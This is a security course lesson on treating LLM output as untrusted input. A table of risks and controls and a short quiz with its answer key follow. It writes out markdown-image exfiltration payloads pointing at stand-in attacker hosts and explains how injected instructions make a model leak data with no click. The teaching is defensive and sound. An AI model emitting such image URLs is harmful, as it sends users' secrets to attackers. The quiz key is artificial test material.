---
kind: lesson
stable_key: ai-security/agents/output-handling
course: ai-security
section: agents
section_title: 'Chapter 3: Agents, Tools and Excessive Agency'
section_position: 3
title: Improper Output Handling
position: 1
estimated_minutes: 20
source:
  - OWASP LLM05:2025 Improper Output Handling
  - OWASP Cross Site Scripting Prevention Cheat Sheet
---

## Model output is user input

Whatever the model writes may be attacker-controlled (through injection), so
treat it like any untrusted input at the place it is used:

| Output goes to | Risk | Control |
|----------------|------|---------|
| browser HTML / markdown | XSS, phishing links, image-based exfiltration (`![](https://evil/?q=secret)`) | escape, sanitise, CSP, block external images |
| SQL | SQL injection | parameterised queries; never run generated SQL with write rights |
| shell / code execution | command injection, RCE | sandbox, allowlisted commands, no `eval` |
| another agent or API | chained injection | schema validation, privilege separation |
| emails / tickets | phishing from your own domain | human review |

The markdown image trick is worth remembering: if a chat UI renders
`![x](https://attacker.example/log?d=SECRET)`, the browser fetches the URL
and the secret leaks with no click.

```knowledge-check
{
 "questions": [
  {
   "id": "ais-out-md-q1",
   "type": "mcq",
   "prompt": "A chat UI renders markdown images from any domain. How can injected instructions leak data without the user clicking?",
   "options": [
    {
     "id": "a",
     "text": "Through the TLS certificate"
    },
    {
     "id": "b",
     "text": "They can't without a click"
    },
    {
     "id": "c",
     "text": "Make the model output an image URL on an attacker's domain with the data in the query string"
    },
    {
     "id": "d",
     "text": "By crashing the browser"
    }
   ],
   "correct": "c",
   "explanation": "The browser loads the image automatically, sending the data to the attacker's server."
  }
 ]
}
```
